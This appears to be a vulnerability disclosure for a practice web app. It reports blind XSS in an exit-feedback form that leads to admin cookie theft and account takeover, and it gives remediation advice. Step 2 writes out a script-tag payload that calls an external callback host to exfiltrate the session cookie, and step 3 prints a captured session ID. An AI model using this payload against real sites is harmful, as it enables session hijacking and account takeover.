## Title
Blind XSS - ClientFlow

## Description
**Affected URL:** https://clientflow.pwnedbox.site/

**Affected Parameter / Field:** `Name` and `Your feedback` (Account Deletion Exit Feedback Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists in the **Name** and **Your feedback** fields of the post-account-deletion feedback form (`https://clientflow[.]pwnedbox.site/feedback.php?reason=deleted`). User-supplied input submitted after deleting an account is stored in the backend database and rendered unescaped inside the administrative feedback review page (`/admin/feedback.php?id=<ID>`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an attacker can inject an external script payload (`<script src=...>`) that executes automatically when an administrator views the feedback submission—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Create a demo account at `https://clientflow].wnedbox.site/register.php`, log in, and click **Delete Account** to reach the exit feedback page (`https://clientflow[.]pwnedbox.site/feedback.php?reason=deleted`).
2. Enter `'"><script src="https://xss[.]report/c/{account_name}"></script>` into the **Name** and **Your feedback** fields and submit the feedback form.
3. Log in to the admin console and open the submitted feedback entry (`https://clientflow[.]pwnedbox.site/admin/feedback.php?id=1`), which immediately triggers the Blind XSS callback on `xss[.]report` and captures the admin's non-`HttpOnly` `PHPSESSID` cookie (`9e6507ff44f15322e7e31fc1cdd412cf`).
4. In an unauthenticated browser session, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://clientflow[.]pwnedbox.site/admin/dashboard.php` to confirm full administrative access.

## POC (Proof of Concept)
**1. Create account, delete it, and submit exit feedback form with payload on https://clientflow.pwnedbox.site/**

<img width="1000" height="494" alt="image" src="https://github.com/user-attachments/assets/ebd77ffa-ce1b-4861-8fcc-a669e8fc4ae2" />

<img width="1000" height="500" alt="image" src="https://github.com/user-attachments/assets/eb7eddc9-b565-4046-abf4-50fd7ec11039" />


**2. Log in as admin and view the submitted feedback**

<img width="1000" height="492" alt="image" src="https://github.com/user-attachments/assets/4ea8db81-b1be-4443-bf01-765549b91304" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1000" height="514" alt="image" src="https://github.com/user-attachments/assets/460c2393-8992-4b51-acf3-93d9ac0443ff" />


**4. Use cookie of admin in normal user's browser session**

<img width="1000" height="498" alt="image" src="https://github.com/user-attachments/assets/b1854104-bf42-4e1b-bcd9-44727b07f6ff" />


**5. Observe admin account takeover**

<img width="1000" height="472" alt="image" src="https://github.com/user-attachments/assets/0424a306-43a9-4d1d-a9b9-92c1a77a3328" />


## Impact
An external attacker can achieve **full administrative account takeover** by registering a disposable account, deleting it, and submitting malicious exit feedback—requiring no victim interaction beyond an administrator reviewing incoming feedback submissions. Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged Admin Console sessions.
* View, modify, or delete all user accounts and feedback submissions captured by the platform.
* Deface the website or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Context-Aware Output Encoding:** Encode all user-supplied feedback and profile fields (`Name`, `Your feedback`, `Full name`, `Email`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`) before rendering them inside `/admin/feedback.php` and `/admin/dashboard.php`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
